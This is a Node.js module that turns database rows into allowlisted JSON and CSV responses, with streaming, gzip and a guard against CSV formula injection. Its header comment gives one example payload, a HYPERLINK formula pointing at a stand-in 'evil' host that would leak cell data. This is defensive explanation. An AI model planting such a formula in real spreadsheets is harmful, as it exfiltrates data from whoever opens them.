/* TURNING ROWS INTO A RESPONSE: JSON and CSV, both from the allowlist.
 *
 * ===========================================================================
 * THE ONE RULE THIS FILE ENFORCES. A response object is built FIELD BY FIELD
 * from the dataset's declared field list. There is no spread of a database row
 * anywhere in it, and a key that is not in the allowlist cannot reach the
 * output even if the query returned it. That is what makes "adding a column
 * exposes nothing" true rather than aspirational, and it is why both formats
 * are built here from one list rather than each walking the row.
 *
 * ===========================================================================
 * CSV AND FORMULA INJECTION, and a correction to the brief worth stating.
 *
 * The brief asks for this to be done "as the Timesheet download does". The
 * Timesheet download does not escape anything: it is XLSX, and
 * src/xlsx-sheet.js writes every cell as t="inlineStr" with no <f> element
 * anywhere in the module — a structural guarantee, which its own comment
 * rightly calls "stronger than escaping a leading character and hoping".
 *
 * CSV has no structure to hide behind. A cell beginning = + - @ or a tab is
 * executed as a formula by Excel, LibreOffice and Google Sheets when the file
 * is opened — so `=HYPERLINK("http://evil/"&A1)` typed into a timesheet remark
 * becomes a live link in whatever a studio opens the export in. So here the
 * escape is real: such a cell is prefixed with a single apostrophe, which every
 * spreadsheet reads as "the rest of this is text" and which survives a
 * round-trip as the original string minus that apostrophe.
 *
 * A LEADING TAB COUNTS, and is the one most escapers miss: a tab before an
 * equals sign is stripped by the parser and the formula runs anyway.
 *
 * ===========================================================================
 * STREAMING. A page is at most 5000 rows, and a row is written to the response
 * as it is serialised rather than built into one string first — so memory is
 * bounded by the row, not by the page. JSON streams the same way: the envelope
 * is written, then the rows one at a time, then the tail.
 */

const zlib = require('node:zlib');

const SCHEMA_VERSION = 1;

/* ===========================================================================
 * ONE VALUE, TYPED.
 *
 * The registry declares a type for every field and this is where it is honoured
 * — so a boolean is true/false rather than 1/0, a number is a number rather
 * than a string, and a date is the plain studio date the database formatted.
 * A reporting tool that has to guess whether `is_active` is 1, "1" or true
 * writes a different guess in every report.
 */
function castValue(field, raw) {
  if (raw === null || raw === undefined) return null;
  switch (field.type) {
    case 'boolean':
      /* MariaDB hands back 0/1 for TINYINT and for a boolean expression; both
         mean the same thing and neither is a boolean. */
      return Boolean(Number(raw)) || raw === true;
    case 'number': {
      const n = Number(raw);
      return Number.isFinite(n) ? n : null;
    }
    case 'date':
    case 'timestamp':
    case 'string':
    default:
      return typeof raw === 'string' ? raw : String(raw);
  }
}

/* ONE ROW, AS AN OBJECT, built from the field list and nothing else. */
function rowFor(fields, row) {
  const out = {};
  for (const field of fields) {
    out[field.name] = castValue(field, row[field.name]);
  }
  return out;
}

/* ===========================================================================
 * CSV.
 */
const FORMULA_START = /^[=+\-@\t\r]/;

function csvCell(value) {
  if (value === null || value === undefined) return '';
  let text = typeof value === 'boolean' ? (value ? 'true' : 'false') : String(value);
  /* THE FORMULA GUARD, BEFORE THE QUOTING. An apostrophe in front, which every
     spreadsheet reads as "this is text". Applied to the raw text so a value
     that is quoted below is still neutralised inside the quotes — the parser
     strips the quotes before it decides whether the cell is a formula. */
  if (FORMULA_START.test(text)) text = `'${text}`;
  if (/[",\n\r]/.test(text)) return `"${text.replace(/"/g, '""')}"`;
  return text;
}

const csvLine = (values) => `${values.map(csvCell).join(',')}\r\n`;

/* ===========================================================================
 * WRITING A RESPONSE.
 *
 * Both writers take the response, the dataset, the fields the client may see,
 * and an async iterator of database rows. They write as they go.
 */
function startJson(res, { dataset, count = null, generatedAt }) {
  res.write('{');
  res.write(`"dataset":${JSON.stringify(dataset)},`);
  res.write(`"schema_version":${SCHEMA_VERSION},`);
  res.write(`"generated_at":${JSON.stringify(generatedAt)},`);
  if (count !== null) res.write(`"count":${Number(count)},`);
  res.write('"data":[');
}

function endJson(res, { nextCursor = null, count = null }) {
  res.write(']');
  /* count AFTER the rows when it was not known in advance, which is the honest
     place for it: a streamed page does not know how many rows it holds until
     it has written them. Both keys are always present in the parsed object, so
     a consumer never has to care which end it was written at. */
  if (count !== null) res.write(`,"count":${Number(count)}`);
  res.write(`,"next_cursor":${nextCursor ? JSON.stringify(nextCursor) : 'null'}`);
  res.write('}');
}

/* UTF-8 WITH A BOM for CSV, and this is a decision with a reason rather than a
   habit. Excel on Windows opens a UTF-8 CSV without a BOM in the system code
   page, which turns Devanagari names and emoji in a remark into mojibake — and
   this studio's data has both. The BOM is three bytes that make Excel read it
   correctly; every other consumer skips it. */
const CSV_BOM = '﻿';

/* GZIP, FOR A PAGE THAT CAN BE FIVE THOUSAND ROWS WIDE.
 *
 * NOT the `compression` middleware: it is not a dependency of this project and
 * adding one to gzip two routes is a poor trade on shared hosting. node:zlib is
 * already here, and a Transform piped into the response gives exactly the same
 * thing for the routes that need it.
 *
 * WHY A SINK RATHER THAN A FLAG. Both bodies this serves are written row by row
 * so that a large page never sits in memory whole; if gzip were a branch at
 * every write() the two paths would drift. Instead the caller asks once for
 * something to write to, and writes to it either way. Ending the gzip stream
 * ends the response, which is why the caller must end the SINK and not res.
 *
 * ONLY WHEN THE CALLER ASKED. Power Query, curl and every HTTP library send
 * Accept-Encoding; a script written against a socket may not, and it gets plain
 * bytes. `Vary` is set either way so a cache in front of this cannot serve
 * compressed bytes to a caller that did not ask for them. */
const sinkFor = (req, res) => {
  res.setHeader('Vary', 'Accept-Encoding, Authorization');
  const accepted = /\bgzip\b/i.test(String(req.headers['accept-encoding'] || ''));
  if (!accepted) return res;
  res.setHeader('Content-Encoding', 'gzip');
  const gz = zlib.createGzip({ level: 6 });
  /* A CLIENT THAT HANGS UP MID-PAGE must not leave the Transform writing into a
     dead socket, which surfaces as an unhandled 'error' and takes the process
     with it. */
  gz.on('error', () => { try { res.end(); } catch { /* already gone */ } });
  gz.pipe(res);
  return gz;
};

module.exports = {
  SCHEMA_VERSION, castValue, rowFor, csvCell, csvLine, startJson, endJson, CSV_BOM,
  sinkFor,
  FORMULA_START,
};
